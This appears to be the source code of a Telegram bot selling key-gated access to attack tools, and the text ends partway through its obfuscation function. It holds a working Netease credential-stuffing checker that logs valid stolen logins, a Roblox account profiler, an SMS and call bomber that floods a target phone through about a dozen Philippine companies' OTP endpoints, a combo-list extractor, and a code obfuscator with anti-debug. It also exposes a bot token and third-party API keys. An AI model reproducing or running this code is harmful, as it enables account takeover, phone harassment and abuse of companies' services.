import os
import random
import json
import datetime
import asyncio
import re
import time
import string
from pathlib import Path
import logging
from typing import Dict, List, Optional, Tuple

import zlib
import gzip
import lzma
import base64
import marshal
import hashlib
import urllib.parse

from Crypto.Cipher import AES
from colorama import init, Fore, Back, Style

from telegram import Update, InputFile, InlineKeyboardMarkup, InlineKeyboardButton, ReplyKeyboardMarkup, ReplyKeyboardRemove, Message, Chat
from telegram.ext import (
    Application,
    CommandHandler,
    CallbackQueryHandler,
    CallbackContext,
    MessageHandler,
    filters,
    ConversationHandler
)
from telegram.error import BadRequest

import requests
from fake_useragent import UserAgent
import concurrent.futures
import threading
import aiohttp

init(autoreset=True)

TOKEN = "7817294681:AAFjJVPteNLDVxOjDri-SH_CFxThKF5PVH8"
ADMIN_ID = 5318214551
KEY_PREFIX = "Cluddy-PrivMium"

ACCESS_FILE = "access.json"
KEYS_FILE = "keys.json"
USER_DROPS_DIR = Path("userdrops")
LOGS_DIR = Path("logs")
GENERATED_DIR = Path("generated")

for directory in [USER_DROPS_DIR, LOGS_DIR, GENERATED_DIR]:
    directory.mkdir(parents=True, exist_ok=True)

DATABASE_FILES = {
    "• 100082 ( ɢᴀʀᴇɴᴀ )": "100082.txt",
    "• 100055 ( ɢᴀʀᴇɴᴀ )": "100055.txt",
    "• 100072 ( ɢᴀʀᴇɴᴀ )": "100072.txt",
    "• 100080 ( ɢᴀʀᴇɴᴀ )": "100080.txt",
    "• ᴀᴜᴛʜ.ʟᴏɢɪɴ.ᴜɴɪᴠᴇʀsᴀʟ": "authgop.txt",
    "• ᴀᴜᴛʜɢᴏᴘ.ɢᴀʀᴇɴᴀ.ᴄᴏᴍ": "authgop2.txt",
    "• ᴄᴏᴍ.ɢᴀʀᴇɴᴀ.ɢᴀsʟɪᴛᴇ": "gaslite.txt",
    "• ɢᴀʀᴇɴᴀ.ᴘʜ": "garena.txt",
    "• ᴍᴏʙɪʟᴇ ʟᴇɢᴇɴᴅs": "mlbb.txt",
    "• ʀᴏʙʟᴏx": "roblox.txt",
    "• ᴄᴀʀ ᴘᴀʀᴋɪɴɢ 1 & 2": "car.txt",
    "• ɴᴇᴛᴇᴀsᴇ": "netease.txt"
}

USER_ACCESS = {}
USER_STATS = {}
ACCESS_KEYS = {}
USED_KEYS = set()

AWAITING_KEY_INPUT = set()
AWAITING_REVOKE_USER = set()
AWAITING_ANNOUNCEMENT = set()
AWAITING_KEY_DURATION = set()
AWAITING_DELETE_KEY = set()
AWAITING_FEEDBACK = set()
AWAITING_KEY_COUNT = set()
AWAITING_FILE_UPLOAD = set()
AWAITING_NETEASE_FILE = set()
AWAITING_ROBLOX_FILE = set()

MAINTENANCE_MODE = False

USER_ROLES = {}
AWAITING_ROLE_USER_ID = set()
AWAITING_ROLE_SELECTION = {}

BOT_DISPLAY_NAME = "ᴄʟᴜᴅ ᴘʀᴇᴍɪᴜᴍ sᴇᴀʀᴄʜᴇʀ"
BOT_STATUS_MESSAGE = "ᴏɴʟɪɴᴇ & ʀᴇᴀᴅʏ ᴛᴏ sᴇʀᴠᴇ"

AES_KEY = b'Ashkupal0829'

# ========== SMS BOMBER VARIABLES ==========
AWAITING_SMS_NUMBER = set()
AWAITING_SMS_AMOUNT = set()
AWAITING_SMS_SERVICES = set()
AWAITING_CUSTOM_SENDER = set()
AWAITING_CUSTOM_MESSAGE = set()

SMS_BOMBER_STATUS = {}
CHECKING_IN_PROGRESS = {}

# ========== NETease CHECKER CLASS ==========
class NeteaseGamesChecker:
    def __init__(self):
        self.session = requests.Session()
        self.ua = UserAgent()
        self.success = 0
        self.failed = 0 
        self.invalid_pass = 0
        self.errors = 0
        self.counter_lock = threading.Lock()
        self.file_lock = threading.Lock()
        
    def get_md5(self, password):
        return hashlib.md5(password.encode()).hexdigest()
        
    def get_random_ua(self):
        return self.ua.random
        
    def save_results(self, result_type, account, extra=""):
        with self.file_lock:
            with open(f"{result_type}.txt", "a") as f:
                f.write(f"{account} {extra}\n")
            
    def check_account(self, account_data):
        try:
            email, password = account_data.split(":")
            email = email.strip()
            password = password.strip()
            
            md5_pwd = self.get_md5(password)
            random_ua = self.get_random_ua()
            
            login_url = "https://account.neteasegames.com/oauth/v2/email/login?lang=en_US"
            login_data = {
                "account": email,
                "hash_password": md5_pwd,
                "client_id": "official",
                "response_type": "cookie",
                "redirect_uri": "https://account.neteasegames.com/account/home?lang=en_US",
                "state": "official_state"
            }
            
            headers = {
                "Pragma": "no-cache",
                "Accept": "*/*",
                "User-Agent": random_ua,
                "recaptcha-token": "HFaDRze01XOl9xfTpGRh5XR1MpM2ZsE0FzP2wvEUggGWxyPWRlA0JmGW9IWW5TK3EYfXVbDEcAQQFFcC4hdk0SbRE_Pz1bahN9KD9idQMjLBJ7ThUiRT9hQipjbBgXGzNTST91anc_CTFWbT5bSDsSOkd1YW5PM3BpaAUSbTx6eQsqeDZTRVAAHxp6byR7YzQhZQJDdFggGicjaTgyVGI3dChURScMSiteLDdrDEcHGjQUMmg2AykFamVcbBhZZgV8KX94PhkjOQR_WhEoQSEqUmttJkcHGzNTST91anc_CTElMxdUTjhSLDMjPkFGPGpXJFMCbTxwcTIWSHoAHwdXWgZ0bzA7DwQ9ezgzFDlxQzotZDRlAzcwXzxSSScMSixMPi57QBRedgZFYSlhYD4FemVZKEkIQ0crFmhuPAs-LyMsbgk_XH9RSFNkR00LDEcAD25ZLzx-aA"
            }
            
            r = self.session.post(login_url, data=login_data, headers=headers, timeout=10)
            response = r.json()
            
            with self.file_lock:
                with open("netease_responses.txt", "a", encoding="utf-8") as f:
                    f.write(f"\n{email}:{password}\n")
                    f.write(json.dumps(response, indent=2))
                    f.write("\n" + "="*50 + "\n")

            if response.get("code") == 1006 and response.get("msg") == "Incorrect account or password.":
                with self.counter_lock:
                    self.invalid_pass += 1
                self.save_results("netease_invalid", f"{email}:{password}", "Invalid password")
                return False, f"❌ Invalid Password: {email}:{password}"
                    
            if "Account does not exist" in str(r.text):
                with self.counter_lock:
                    self.failed += 1
                self.save_results("netease_failed", f"{email}:{password}", "Account does not exist")
                return False, f"❌ Account does not exist: {email}:{password}"
                
            if response.get("code") == 0:
                info_url = "https://account.neteasegames.com/ucenter/user/info?lang=en_US"
                info_headers = {
                    "User-Agent": random_ua,
                    "Pragma": "no-cache", 
                    "Accept": "*/*"
                }
                
                r = self.session.get(info_url, headers=info_headers, timeout=10)
                info = r.json()
                
                user_id = info["user"]["user_id"]
                name = info["user"]["account_name"] 
                location = info["user"]["location"]
                
                with self.counter_lock:
                    self.success += 1
                self.save_results("netease_success", f"{email}:{password}", f"ID:{user_id}|Name:{name}|Location:{location}")
                
                return True, f"""
✅ **NETEASE ACCOUNT FOUND!**
┣ 📧 **Email:** `{email}`
┣ 🔑 **Password:** `{password}`
┣ 🆔 **User ID:** `{user_id}`
┣ 👤 **Name:** `{name}`
┣ 📍 **Location:** `{location}`
┗ 🔓 **Status:** Active Premium Account"""
                
            else:
                error_msg = response.get("message", "Unknown error")
                with self.counter_lock:
                    self.failed += 1
                self.save_results("netease_failed", f"{email}:{password}", error_msg)
                return False, f"❌ Failed: {email}:{password} - {error_msg}"
                
        except Exception as e:
            with self.counter_lock:
                self.errors += 1
            self.save_results("netease_errors", f"{email}:{password}", str(e))
            return False, f"❌ Error: {email}:{password} - {str(e)}"

# ========== Roblox LOOKUP CLASS ==========
class RobloxLookup:
    def __init__(self):
        self.session = requests.Session()
        self.session.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
        })
    
    def parse_date(self, date_str):
        formats = ["%Y-%m-%dT%H:%M:%S.%fZ", "%Y-%m-dT%H:%M:%SZ"]
        for fmt in formats:
            try:
                return datetime.datetime.strptime(date_str, fmt).strftime("%Y-%m-%d")
            except ValueError:
                continue
        return "Unknown Date"
    
    def get_user_info(self, username, password):
        try:
            user_lookup_url = "https://users.roblox.com/v1/usernames/users"
            response = self.session.post(user_lookup_url, json={"usernames": [username]})
            response.raise_for_status()
            user_data = response.json().get("data", [])[0]
            user_id = user_data["id"]

            profile = self.session.get(f"https://users.roblox.com/v1/users/{user_id}").json()
            friends = self.session.get(f"https://friends.roblox.com/v1/users/{user_id}/friends/count").json().get("count", 0)
            followers = self.session.get(f"https://friends.roblox.com/v1/users/{user_id}/followers/count").json().get("count", 0)
            badges = self.session.get(f"https://badges.roblox.com/v1/users/{user_id}/badges?limit=100").json().get("data", [])
            groups = self.session.get(f"https://groups.roblox.com/v1/users/{user_id}/groups/roles").json()
            collectibles = self.session.get(f"https://inventory.roblox.com/v1/users/{user_id}/assets/collectibles?limit=10").json().get("data", [])
            avatar = f"https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds={user_id}&size=150x150&format=Png"

            info = {
                "USER": username,
                "PASS": password,
                "UserID": user_id,
                "Username": profile.get("name"),
                "DisplayName": profile.get("displayName"),
                "ProfileURL": f"https://www.roblox.com/users/{user_id}/profile",
                "Description": profile.get("description", "N/A"),
                "IsBanned": profile.get("isBanned", False),
                "AccountAgeDays": profile.get("age"),
                "JoinDate": self.parse_date(profile.get("created")),
                "BadgeCount": len(badges),
                "CollectibleCount": len(collectibles),
                "GroupCount": len(groups.get("data", [])),
                "FriendCount": friends,
                "FollowerCount": followers,
                "Avatar": avatar
            }
            
            return True, info
            
        except Exception as e:
            return False, f"Error fetching {username}: {str(e)}"

# ========== SMS BOMBER CLASSES ==========
class Colors:
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    CYAN = '\033[96m'
    BLUE = '\033[94m'
    MAGENTA = '\033[95m'
    GRAY = '\033[90m'
    WHITE = '\033[97m'
    BOLD = '\033[1m'
    RESET = '\033[0m'

class SMSBomber:
    def __init__(self):
        self.success_count = 0
        self.fail_count = 0
        self.custom_sender_name = "User"
        self.custom_message = "Test Message"

    def set_custom_data(self, sender_name="User", message="Test Message"):
        self.custom_sender_name = sender_name
        self.custom_message = message

    def random_string(self, length):
        chars = string.ascii_lowercase + string.digits
        return ''.join(random.choice(chars) for _ in range(length))

    def random_gmail(self):
        return f"{self.random_string(8)}@gmail.com"

    def random_uid(self):
        return self.random_string(28)

    def random_device_id(self):
        return self.random_string(16)

    def normalize_phone_number(self, phone):
        phone = phone.replace(' ', '')
        
        if phone.startswith('0'):
            return '+63' + phone[1:]
        elif phone.startswith('63') and not phone.startswith('+63'):
            return '+' + phone
        elif not phone.startswith('+63') and len(phone) == 10:
            return '+63' + phone
        elif not phone.startswith('+'):
            return '+63' + phone
        
        return phone

    async def send_custom_sms(self, number_to_send):
        """Send custom SMS using the m2techtronix service"""
        try:
            normalized_number = self.normalize_phone_number(number_to_send)
            
            if not normalized_number:
                return False

            suffix = '-freed0m'
            credits = '\n\nCreated by: ANTRAX'
            if self.custom_message.endswith(suffix):
                with_suffix = self.custom_message
            else:
                with_suffix = f"{self.custom_message} {suffix}"
            final_text = f"{with_suffix}{credits}"

            command_array = [
                'free.text.sms',
                '421',
                normalized_number,
                '2207117BPG',
                'fuT8-dobSdyEFRuwiHrxiz:APA91bHNbeMP4HxJR-eBEAS0lf9fyBPg-HWWd21A9davPtqxmU-J-TTQWf28KXsWnnTnEAoriWq3TFG8Xdcp83C6GrwGka4sTd_6qnlqbfN4gP82YaTgvvg',
                final_text
            ]

            headers = {
                'User-Agent': 'Dalvik/2.1.0 (Linux; U; Android 15; 2207117BPG Build/AP3A.240905.015.A2)',
                'Connection': 'Keep-Alive',
                'Content-Type': 'application/x-www-form-urlencoded'
            }

            data = {
                'UID': self.random_uid(),
                'humottaee': 'Processing',
                'Email': self.random_gmail(),
                '$Oj0O%K7zi2j18E': json.dumps(command_array),
                'device_id': self.random_device_id(),
                'Photo': 'https://lh3.googleusercontent.com/a/ACg8ocJyIdNL-vWOcm_v4Enq2PRZRcNaU_c8Xt0DJ1LNvmtKDiVQ-A=s96-c',
                'Name': self.custom_sender_name
            }

            async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=10)) as session:
                async with session.post(
                    'https://sms.m2techtronix.com/v13/sms.php',
                    data=urllib.parse.urlencode(data),
                    headers=headers
                ) as response:
                    return True
        except Exception as e:
            return False

    async def send_ezloan(self, number_to_send):
        try:
            headers = {
                'User-Agent': 'okhttp/4.9.2',
                'Accept': 'application/json',
                'Content-Type': 'application/json',
            }
            
            data = {
                "businessId": "EZLOAN",
                "contactNumber": number_to_send,
                "appsflyerIdentifier": "1760444943092-3966994042140191452"
            }
            
            async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=10)) as session:
                async with session.post(
                    'https://gateway.ezloancash.ph/security/auth/otp/request',
                    headers=headers,
                    json=data
                ) as response:
                    return True
        except Exception as e:
            return False

    async def send_xpress(self, number_to_send, i):
        try:
            formatted_num = self.format_number(number_to_send)
            data = {
                "FirstName": "user",
                "LastName": "test",
                "Email": f"user{int(time.time() * 1000)}_{i}@gmail.com",
                "Phone": formatted_num,
                "Password": "Pass1234",
                "ConfirmPassword": "Pass1234",
                "FingerprintVisitorId": "TPt0yCuOFim3N3rzvrL1",
                "FingerprintRequestId": "1757149666261.Rr1VvG",
            }
            
            headers = {
                "User-Agent": "Dalvik/2.1.0",
                "Content-Type": "application/json",
            }
            
            async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=8)) as session:
                async with session.post(
                    "https://api.xpress.ph/v1/api/XpressUser/CreateUser/SendOtp",
                    headers=headers,
                    json=data
                ) as response:
                    return True
        except Exception:
            return False

    async def send_abenson(self, number_to_send):
        try:
            data = {
                "contact_no": number_to_send,
                "login_token": "undefined"
            }
            
            headers = {
                'User-Agent': 'okhttp/4.9.0',
                'Content-Type': 'application/x-www-form-urlencoded',
            }
            
            async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=8)) as session:
                async with session.post(
                    'https://api.mobile.abenson.com/api/public/membership/activate_otp',
                    headers=headers,
                    data=data
                ) as response:
                    return True
        except Exception:
            return False

    async def send_excellent_lending(self, number_to_send):
        try:
            coordinates = [
                {"lat": "14.5995", "long": "120.9842"},
                {"lat": "14.6760", "long": "121.0437"},
                {"lat": "14.8648", "long": "121.0418"}
            ]
            user_agents = [
                'okhttp/4.12.0',
                'okhttp/4.9.2',
                'Dart/3.6 (dart:io)',
            ]
            
            coord = random.choice(coordinates)
            agent = random.choice(user_agents)
            
            data = {
                "domain": number_to_send,
                "cat": "login",
                "previous": False,
                "financial": "efe35521e51f924efcad5d61d61072a9"
            }
            
            headers = {
                'User-Agent': agent,
                'Content-Type': 'application/json; charset=utf-8',
                'x-latitude': coord["lat"],
                'x-longitude': coord["long"]
            }
            
            async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=8)) as session:
                async with session.post(
                    'https://api.excellenteralending.com/dllin/union/rehabilitation/dock',
                    headers=headers,
                    json=data
                ) as response:
                    return True
        except Exception:
            return False

    async def send_fortune_pay(self, number_to_send):
        try:
            data = {
                "deviceId": "c31a9bc0-652d-11f0-88cf-9d4076456969",
                "deviceType": "GOOGLE_PLAY",
                "companyId": "4bf735e97269421a80b82359e7dc2288",
                "dialCode": "+63",
                "phoneNumber": number_to_send.replace('0', '', 1) if number_to_send.startswith('0') else number_to_send
            }
            
            headers = {
                'User-Agent': 'Dart/3.6 (dart:io)',
                'Content-Type': 'application/json',
                'app-type': 'GOOGLE_PLAY',
                'authorization': 'Bearer',
            }
            
            async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=8)) as session:
                async with session.post(
                    'https://api.fortunepay.com.ph/customer/v2/api/public/service/customer/register',
                    headers=headers,
                    json=data
                ) as response:
                    return True
        except Exception:
            return False

    async def send_wemove(self, number_to_send):
        try:
            data = {
                "phone_country": "+63",
                "phone_no": number_to_send.replace('0', '', 1) if number_to_send.startswith('0') else number_to_send
            }
            
            headers = {
                'User-Agent': 'okhttp/4.9.3',
                'Content-Type': 'application/json',
                'xuid_type': 'user',
                'source': 'customer',
                'authorization': 'Bearer'
            }
            
            async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=8)) as session:
                async with session.post(
                    'https://api.wemove.com.ph/auth/users',
                    headers=headers,
                    json=data
                ) as response:
                    return True
        except Exception:
            return False

    async def send_lbc(self, number_to_send):
        try:
            data = {
                "verification_type": "mobile",
                "client_email": f"{self.random_string(8)}@gmail.com",
                "client_contact_code": "+63",
                "client_contact_no": number_to_send.replace('0', '', 1) if number_to_send.startswith('0') else number_to_send,
                "app_log_uid": self.random_string(16),
            }
            
            headers = {
                'User-Agent': 'Dart/2.19 (dart:io)',
                'Content-Type': 'application/x-www-form-urlencoded',
            }
            
            async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=8)) as session:
                async with session.post(
                    'https://lbcconnect.lbcapps.com/lbcconnectAPISprint2BPSGC/AClientThree/processInitRegistrationVerification',
                    headers=headers,
                    data=data
                ) as response:
                    return True
        except Exception:
            return False

    async def send_pickup_coffee(self, number_to_send):
        try:
            user_agents = ['okhttp/4.12.0', 'okhttp/4.9.2', 'Dart/3.6 (dart:io)']
            formatted_num = self.format_number(number_to_send)
            
            data = {
                "mobile_number": formatted_num,
                "login_method": "mobile_number"
            }
            
            headers = {
                'User-Agent': random.choice(user_agents),
                'Content-Type': 'application/json',
            }
            
            async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=8)) as session:
                async with session.post(
                    'https://production.api.pickup-coffee.net/v2/customers/login',
                    headers=headers,
                    json=data
                ) as response:
                    return True
        except Exception:
            return False

    async def send_honey_loan(self, number_to_send):
        try:
            data = {
                "phone": number_to_send,
                "is_rights_block_accepted": 1
            }
            
            headers = {
                'User-Agent': 'Mozilla/5.0 (Linux; Android 15)',
                'Content-Type': 'application/json',
            }
            
            async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=8)) as session:
                async with session.post(
                    'https://api.honeyloan.ph/api/client/registration/step-one',
                    headers=headers,
                    json=data
                ) as response:
                    return True
        except Exception:
            return False

    async def send_komo_ph(self, number_to_send):
        try:
            headers = {
                'Content-Type': 'application/json',
                'Signature': 'ET/C2QyGZtmcDK60Jcavw2U+rhHtiO/HpUTT4clTiISFTIshiM58ODeZwiLWqUFo51Nr5rVQjNl6Vstr82a8PA==',
                'Ocp-Apim-Subscription-Key': 'cfde6d29634f44d3b81053ffc6298cba'
            }
            
            data = {
                "mobile": number_to_send,
                "transactionType": 6
            }
            
            async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=8)) as session:
                async with session.post(
                    'https://api.komo.ph/api/otp/v5/generate',
                    headers=headers,
                    json=data
                ) as response:
                    return True
        except Exception:
            return False

    async def send_s5_otp(self, phone_number):
        try:
            normalized_phone = self.normalize_phone_number(phone_number)
            headers = {
                'accept': 'application/json, text/plain, */*',
                'accept-language': 'en',
                'content-type': 'multipart/form-data;',
                'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36',
            }

            body = f"phone_number={normalized_phone}"

            async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=8)) as session:
                async with session.post(
                    'https://api.s5.com/player/api/v1/otp/request',
                    headers=headers,
                    data=body
                ) as response:
                    return True
        except Exception:
            return False

    async def send_call_bomb(self, phone_number):
        """Call bombing service integration"""
        try:
            normalized_phone = self.normalize_phone_number(phone_number).replace('+', '')
            
            if not normalized_phone.startswith('63'):
                return False

            headers = {'Content-Type': 'application/json'}
            data = json.dumps({"phone": f"+{normalized_phone}"})
            
            async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=15)) as session:
                async with session.post(
                    "https://call-bomb.onrender.com/",
                    data=data,
                    headers=headers
                ) as response:
                    if response.status == 200:
                        result = await response.json()
                        if result.get('success'):
                            return True
                    return False
        except Exception:
            return False

    def format_number(self, number):
        if number.startswith('+63'):
            return number
        elif number.startswith('09'):
            return '+63' + number[2:]
        elif number.startswith('9'):
            return '+63' + number
        else:
            return number

    def get_all_services(self):
        return [
            "CUSTOM_SMS", "EZLOAN", "XPRESS", "ABENSON", "EXCELLENT_LENDING",
            "FORTUNE_PAY", "WEMOVE", "LBC", "PICKUP_COFFEE", "HONEY_LOAN",
            "KOMO_PH", "S5_OTP", "CALL_BOMB"
        ]

    async def execute_attack(self, number_to_send, amount, selected_services=None):
        if selected_services is None:
            selected_services = self.get_all_services()
        
        logging.info(f"Starting SMS attack on {number_to_send} with {amount} batches")
        
        for i in range(1, amount + 1):
            tasks = []
            service_names = []

            for service_name in selected_services:
                if service_name == "CUSTOM_SMS":
                    tasks.append(self.send_custom_sms(number_to_send))
                    service_names.append("CUSTOM SMS")
                elif service_name == "EZLOAN":
                    tasks.append(self.send_ezloan(number_to_send))
                    service_names.append("EZLOAN")
                elif service_name == "XPRESS":
                    tasks.append(self.send_xpress(number_to_send, i))
                    service_names.append("XPRESS PH")
                elif service_name == "ABENSON":
                    tasks.append(self.send_abenson(number_to_send))
                    service_names.append("ABENSON")
                elif service_name == "EXCELLENT_LENDING":
                    tasks.append(self.send_excellent_lending(number_to_send))
                    service_names.append("EXCELLENT LENDING")
                elif service_name == "FORTUNE_PAY":
                    tasks.append(self.send_fortune_pay(number_to_send))
                    service_names.append("FORTUNE PAY")
                elif service_name == "WEMOVE":
                    tasks.append(self.send_wemove(number_to_send))
                    service_names.append("WEMOVE")
                elif service_name == "LBC":
                    tasks.append(self.send_lbc(number_to_send))
                    service_names.append("LBC CONNECT")
                elif service_name == "PICKUP_COFFEE":
                    tasks.append(self.send_pickup_coffee(number_to_send))
                    service_names.append("PICKUP COFFEE")
                elif service_name == "HONEY_LOAN":
                    tasks.append(self.send_honey_loan(number_to_send))
                    service_names.append("HONEY LOAN")
                elif service_name == "KOMO_PH":
                    tasks.append(self.send_komo_ph(number_to_send))
                    service_names.append("KOMO PH")
                elif service_name == "S5_OTP":
                    tasks.append(self.send_s5_otp(number_to_send))
                    service_names.append("S5.COM")
                elif service_name == "CALL_BOMB":
                    tasks.append(self.send_call_bomb(number_to_send))
                    service_names.append("CALL BOMB")

            results = await asyncio.gather(*tasks, return_exceptions=True)
            
            batch_success = 0
            batch_fail = 0
            
            for service_name, result in zip(service_names, results):
                if result is True:
                    self.success_count += 1
                    batch_success += 1
                else:
                    self.fail_count += 1
                    batch_fail += 1

            logging.info(f"Batch {i}/{amount} completed: {batch_success} success, {batch_fail} failed")
            
            if i < amount:
                delay = random.randint(2, 4)
                await asyncio.sleep(delay)

        return {
            "success": self.success_count,
            "failed": self.fail_count,
            "total": self.success_count + self.fail_count
        }

# ========== URL & DUPLICATE REMOVER CLASS ==========
class URLDuplicateRemover:
    def __init__(self):
        self.processed = 0
        self.saved = 0
        
    def print_banner(self):
        banner = f"""
{Fore.CYAN}╔══════════════════════════════════════════╗
║         URL Remover & Credentials          ║
║        Extractor v1.0 - Advanced          ║
╚══════════════════════════════════════════╝{Style.RESET_ALL}
"""
        return banner
    
    def loading_animation(self):
        for _ in range(100):
            time.sleep(0.01)
    
    def remove_url_and_keep_user_pass(self, line, remove_urls=True):
        if not remove_urls:
            return line.strip()
        match = re.search(r'([^:]+:[^:]+)$', line.strip())
        if match:
            return match.group(1)
        return None
    
    def process_file(self, input_file, output_file, remove_duplicates=False):
        self.processed = 0
        self.saved = 0
        
        try:
            # Count total lines
            total_lines = sum(1 for _ in open(input_file, 'r', encoding='utf-8', errors='ignore'))
            
            unique_creds = set()
            
            with open(input_file, 'r', encoding='utf-8', errors='ignore') as infile, \
                 open(output_file, 'w', encoding='utf-8') as outfile:
                
                for line in infile:
                    self.processed += 1
                    result = self.remove_url_and_keep_user_pass(line, not remove_duplicates)
                    if result:
                        if remove_duplicates and result not in unique_creds:
                            unique_creds.add(result)
                            outfile.write(result + '\n')
                            self.saved += 1
                        elif not remove_duplicates:
                            outfile.write(result + '\n')
                            self.saved += 1
                            
            return True, self.processed, self.saved
            
        except FileNotFoundError:
            return False, 0, 0
        except Exception as e:
            return False, 0, 0

# ========== ENCRYPTION FUNCTIONS ==========
def anti_debug_code():
    return """
import sys
if hasattr(sys, 'gettrace') and sys.gettrace():
    sys.exit("[!] Debugger Detected!")
"""

def aes_encrypt(data):
    cipher = AES.new(hashlib.sha256(AES_KEY).digest()[:32], AES.MODE_EAX)
    ciphertext, tag = cipher.encrypt_and_digest(data)
    return cipher.nonce + tag + ciphertext

def aes_decrypt(data, key):
    nonce = data[:16]
    tag = data[16:32]
    ciphertext = data[32:]
    cipher = AES.new(hashlib.sha256(key).digest()[:32], AES.MODE_EAX, nonce)
    return cipher.decrypt_and_verify(ciphertext, tag)

async def encrypt_data_async(data_content: str, method: int, encode_count: int):
    data_content = data_content.replace('\x00', '')
    original_bytes = data_content.encode('utf-8')

    processed_data = original_bytes
    xor_key_for_decoder = None

    marshal_methods = [1, 17, 18, 19, 20, 21, 22, 23, 24, 25, 26, 27, 28, 29, 30, 31, 32, 33, 34, 35, 36, 37, 38, 39, 40, 42, 44]
    if method in marshal_methods:
        try:
            compiled_code = compile(data_content, '<x>', 'exec')
            processed_data = marshal.dumps(compiled_code)
        except SyntaxError as e:
            logging.error(f"SyntaxError during initial compile of Python code: {e}")
            raise
        except Exception as e:
            logging.error(f"Unexpected error during initial compile/marshal: {e}")
            raise

    final_output_data = processed_data

    for iteration in range(encode_count):
        current_data_for_iteration = final_output_data

        try:
            if method == 1:
                pass
            elif method == 2:
                final_output_data = zlib.compress(current_data_for_iteration)
            elif method == 3:
                final_output_data = base64.b16encode(current_data_for_iteration)
            elif method == 4:
                final_output_data = base64.b32encode(current_data_for_iteration)
            elif method == 5:
                final_output_data = base64.b64encode(current_data_for_iteration)
            elif method == 6:
                final_output_data = lzma.compress(current_data_for_iteration)
            elif method == 7:
                final_output_data = gzip.compress(current_data_for_iteration)

            elif method == 8:
                final_output_data = base64.b16encode(zlib.compress(current_data_for_iteration))
            elif method == 9:
                final_output_data = base64.b32encode(zlib.compress(current_data_for_iteration))
            elif method == 10:
                final_output_data = base64.b64encode(zlib.compress(current_data_for_iteration))
            elif method == 11:
                final_output_data = base64.b16encode(gzip.compress(current_data_for_iteration))
            elif method == 12:
                final_output_data = base64.b32encode(gzip.compress(current_data_for_iteration))
            elif method == 13:
                final_output_data = base64.b64encode(gzip.compress(current_data_for_iteration))
            elif method == 14:
                final_output_data = base64.b16encode(lzma.compress(current_data_for_iteration))
            elif method == 15:
                final_output_data = base64.b32encode(lzma.compress(current_data_for_iteration))
            elif method == 16:
                final_output_data = base64.b64encode(lzma.compress(current_data_for_iteration))

            elif method in [17, 18, 19]:
                if method == 17: final_output_data = zlib.compress(current_data_for_iteration)
                elif method == 18: final_output_data = gzip.compress(current_data_for_iteration)
                elif method == 19: final_output_data = lzma.compress(current_data_for_iteration)
            elif method in [20, 21, 22]:
                if method == 20: final_output_data = base64.b16encode(current_data_for_iteration)
                elif method == 21: final_output_data = base64.b32encode(current_data_for_iteration)
                elif method == 22: final_output_data = base64.b64encode(current_data_for_iteration)

            elif method == 23:
                final_output_data = base64.b16encode(zlib.compress(current_data_for_iteration))
            elif method == 24:
                final_output_data = base64.b32encode(zlib.compress(current_data_for_iteration))
            elif method == 25:
                final_output_data = base64.b64encode(zlib.compress(current_data_for_iteration))
            elif method == 26:
                final_output_data = base64.b16encode(lzma.compress(current_data_for_iteration))
            elif method == 27:
                final_output_data = base64.b32encode(lzma.compress(current_data_for_iteration))
            elif method == 28:
                final_output_data = base64.b64encode(lzma.compress(current_data_for_iteration))
            elif method == 29:
                final_output_data = base64.b16encode(gzip.compress(current_data_for_iteration))
            elif method == 30:
                final_output_data = base64.b32encode(gzip.compress(current_data_for_iteration))
            elif method == 31:
                final_output_data = base64.b64encode(gzip.compress(current_data_for_iteration))
            elif method == 32:
                compressed_intermediate = zlib.compress(current_data_for_iteration)
                lzma_intermediate = lzma.compress(compressed_intermediate)
                final_output_data = base64.b16encode(lzma_intermediate)
            elif method == 33:
                compressed_intermediate = zlib.compress(current_data_for_iteration)
                lzma_intermediate = lzma.compress(compressed_intermediate)
                final_output_data = base64.b32encode(lzma_intermediate)
            elif method == 34:
                compressed_intermediate = zlib.compress(current_data_for_iteration)
                lzma_intermediate = lzma.compress(compressed_intermediate)
                final_output_data = base64.b64encode(lzma_intermediate)
            elif method == 35:
                compressed_intermediate = zlib.compress(current_data_for_iteration)
                gzip_intermediate = gzip.compress(compressed_intermediate)
                final_output_data = base64.b16encode(gzip_intermediate)
            elif method == 36:
                compressed_intermediate = zlib.compress(current_data_for_iteration)
                gzip_intermediate = gzip.compress(compressed_intermediate)
                final_output_data = base64.b32encode(gzip_intermediate)
            elif method == 37:
                compressed_intermediate = zlib.compress(current_data_for_iteration)
                gzip_intermediate = gzip.compress(compressed_intermediate)
                final_output_data = base64.b64encode(gzip_intermediate)
            elif method == 38:
                zlib_data = zlib.compress(current_data_for_iteration)
                lzma_data = lzma.compress(zlib_data)
                gzip_data = gzip.compress(lzma_data)
                final_output_data = base64.b16encode(gzip_data)
            elif method == 39:
                zlib_data = zlib.compress(current_data_for_iteration)
                lzma_data = lzma.compress(zlib_data)
                gzip_data = gzip.compress(lzma_data)
                final_output_data = base64.b32encode(gzip_data)
            elif method == 40:
                zlib_data = zlib.compress(current_data_for_iteration)
                lzma_data = lzma.compress(zlib_data)
                gzip_data = gzip.compress(lzma_data)
                final_output_data = base64.b64encode(gzip_data)
            elif method == 41:
                final_output_data = base64.b64encode(current_data_for_iteration)

            elif method == 42:
                if iteration == 0:
                    temp_data = zlib.compress(current_data_for_iteration)
                    temp_data = lzma.compress(temp_data)
                    temp_data = aes_encrypt(temp_data)
                    final_output_data = base64.b64encode(temp_data)
                else:
                    temp_data = base64.b64decode(current_data_for_iteration)
                    temp_data = aes_decrypt(temp_data, AES_KEY)
